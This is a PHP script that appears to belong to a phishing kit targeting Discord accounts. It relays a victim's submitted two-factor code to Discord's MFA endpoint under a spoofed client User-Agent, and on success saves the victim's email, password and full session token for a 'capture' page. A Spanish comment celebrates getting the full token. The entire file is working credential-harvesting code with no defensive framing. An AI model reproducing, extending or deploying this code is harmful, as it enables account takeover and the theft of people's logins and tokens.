<?php
session_start();
$code = $_POST['code'] ?? '';
$email = $_SESSION['mfa_email'] ?? '';

$payload = json_encode([
    'code'     => $code,
    'ticket'   => $_SESSION['mfa_token'],
    'login_source' => null,
    'gift_code_sku_id' => null,
]);

$ch = curl_init('https://discord.com/api/v9/auth/mfa');
curl_setopt_array($ch, [
    CURLOPT_POST => true,
    CURLOPT_POSTFIELDS => $payload,
    CURLOPT_RETURNTRANSFER => true,
    CURLOPT_HTTPHEADER => [
        'Content-Type: application/json',
        'User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) discord/1.0.9166 Chrome/120.0.0.0 Electron/28.0.0 Safari/537.36',
    ],
]);
$res = json_decode(curl_exec($ch), true);
curl_close($ch);

if (!empty($res['token'])) {
    // 2FA pasado — tenemos token completo
    $_SESSION['valid_email'] = $email;
    $_SESSION['valid_password'] = $_SESSION['mfa_password'] ?? '';
    $_SESSION['token'] = $res['token'];
    header('Location: capture.php?valid=1');
} else {
    header('Location: /2fa.html?error=1');
}
exit;
